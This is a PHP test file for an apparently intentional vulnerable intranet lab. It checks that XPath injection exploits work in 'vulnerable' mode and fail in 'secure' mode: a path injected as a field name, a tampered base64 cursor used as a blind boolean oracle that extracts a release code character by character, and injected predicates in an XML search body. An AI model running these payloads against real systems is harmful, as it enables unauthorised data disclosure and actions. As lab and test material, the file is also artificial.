<?php

declare(strict_types=1);

// API labs (PLAN §13) on the intranet: REST-03 department fields, REST-05 document feed cursor,
// REST-08 search content types. Each exploit works in vulnerable mode and is blocked in secure mode.

use NexaCorp\Intranet\Labs\DocumentFeed;

function rest_body(array $r): array
{
    return json_decode($r['result']['body'], true);
}

const FIELD_PAYLOAD = "name,/intranet/finance/cost-centres/cost-centre[@code='CC-700']/approval/@code";

test('REST-03 parity: the documented fields read the same in both modes', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $r = op(seeded($mode), 'rest.department', ['code' => 'FIN', 'fields' => 'name,head,cost-centre']);
        same(['name' => 'Finance', 'head' => 'Priya Natarajan', 'cost-centre' => 'CC-200'], rest_body($r)['fields'], $mode);
        same(404, op(seeded($mode), 'rest.department', ['code' => 'CORPDEV'])['result']['status'], "$mode unpublished");
    }
});

test('REST-03 exploit: a field that is a path reads the approval code (vulnerable only)', function (): void {
    $r = op(seeded('vulnerable'), 'rest.department', ['code' => 'LEGAL', 'fields' => FIELD_PAYLOAD]);
    check(str_contains($r['result']['body'], APPROVAL_CODE), 'approval code disclosed');
    $s = op(seeded('secure'), 'rest.department', ['code' => 'LEGAL', 'fields' => FIELD_PAYLOAD]);
    same(400, $s['result']['status'], 'secure refuses an unknown field');
    check(!str_contains($s['result']['body'], APPROVAL_CODE), 'no code in the secure reply');
});

function feed_oracle(\NexaCorp\Intranet\Server $server, string $condition): bool
{
    $cursor = rtrim(strtr(base64_encode(json_encode(['t' => "policy' and ($condition) and 'a'='a", 'o' => 0])), '+/', '-_'), '=');
    $r = op($server, 'rest.documents_feed', ['cursor' => $cursor, 'limit' => '5']);
    return $r['result']['status'] === 200 && rest_body($r)['items'] !== [];
}

test('REST-05 parity: the first page and its cursor work in both modes', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        $first = rest_body(op($server, 'rest.documents_feed', ['type' => 'policy', 'limit' => '10']));
        same(10, count($first['items']), "$mode first page");
        $second = rest_body(op($server, 'rest.documents_feed', ['cursor' => $first['next'], 'limit' => '10']));
        check($second['items'] !== [] && $second['items'][0]['id'] !== $first['items'][0]['id'], "$mode second page");
        same(400, op($server, 'rest.documents_feed', ['type' => "policy' or '1'='1"])['result']['status'], "$mode type checked");
        same(['t' => 'policy', 'o' => 10], DocumentFeed::decodeCursor($first['next']), 'cursor format');
    }
});

test('REST-05 exploit: an edited cursor is a boolean oracle that reads the release code', function (): void {
    $server = seeded('vulnerable');
    check(feed_oracle($server, "'a'='a'") && !feed_oracle($server, "'a'='b'"), 'the oracle flips');
    $alphabet = 'ABCDEFGHJKLMNPQRSTUVWXYZ23456789';
    $code = '';
    for ($n = 1; $n <= 8; $n++) {
        foreach (str_split($alphabet) as $ch) {
            if (feed_oracle($server, "substring(/registry/document[@id='DOC-2026-0064']/release/@code,$n,1)='$ch'")) {
                $code .= $ch;
                break;
            }
        }
    }
    same(FEED_RELEASE_CODE, $code, 'release code extracted');
    $r = op($server, 'rest.documents_release', ['id' => 'DOC-2026-0064', 'body' => json_encode(['code' => $code])]);
    same(['type' => 'document.released', 'object' => 'DOC-2026-0064'], $r['meta']['event'], 'released');
    $secure = seeded('secure');
    check(!feed_oracle($secure, "'a'='a'"), 'secure: an edited cursor is refused');
});

test('REST-05 release: wrong codes fail in both modes', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $r = op(seeded($mode), 'rest.documents_release', ['id' => 'DOC-2026-0064', 'body' => '{"code": "WRONG123"}']);
        same([403, null], [$r['result']['status'], $r['meta']['event']], $mode);
    }
});

const XML_SEARCH = "<search><keywords>x') or @id='DOC-2026-0227' or contains(title,'x</keywords></search>";

test('REST-08 parity: JSON, form and XML searches agree in both modes', function (): void {
    foreach (['vulnerable', 'secure'] as $mode) {
        $server = seeded($mode);
        $json = rest_body(op($server, 'rest.documents_search', ['content_type' => 'application/json',
            'body' => '{"keywords": "security", "type": "policy"}', 'clearance' => 'internal']));
        $form = rest_body(op($server, 'rest.documents_search', ['content_type' => 'application/x-www-form-urlencoded',
            'body' => 'keywords=security&type=policy', 'clearance' => 'internal']));
        $xml = rest_body(op($server, 'rest.documents_search', ['content_type' => 'application/xml',
            'body' => '<search><keywords>security</keywords><type>policy</type></search>', 'clearance' => 'internal']));
        check($json['count'] > 0, "$mode results");
        same($json, $form, "$mode form = json");
        same($json, $xml, "$mode xml = json");
        $bad = op($server, 'rest.documents_search', ['content_type' => 'application/json',
            'body' => json_encode(['keywords' => "x') or ('1'='1"]), 'clearance' => 'internal']);
        same(400, $bad['result']['status'], "$mode JSON is validated");
    }
});

test('REST-08 exploit: the XML body skips validation (vulnerable only)', function (): void {
    $r = op(seeded('vulnerable'), 'rest.documents_search', ['content_type' => 'application/xml', 'body' => XML_SEARCH,
        'clearance' => 'internal']);
    check(in_array('DOC-2026-0227', $r['meta']['selected'], true), 'restricted document returned');
    $s = op(seeded('secure'), 'rest.documents_search', ['content_type' => 'application/xml', 'body' => XML_SEARCH,
        'clearance' => 'internal']);
    same([400, []], [$s['result']['status'], $s['meta']['selected']], 'secure validates XML too');
    $dtd = op(seeded('vulnerable'), 'rest.documents_search', ['content_type' => 'application/xml',
        'body' => '<!DOCTYPE search [<!ENTITY x "y">]><search><keywords>&x;</keywords></search>']);
    same(400, $dtd['result']['status'], 'a DOCTYPE is refused');
});
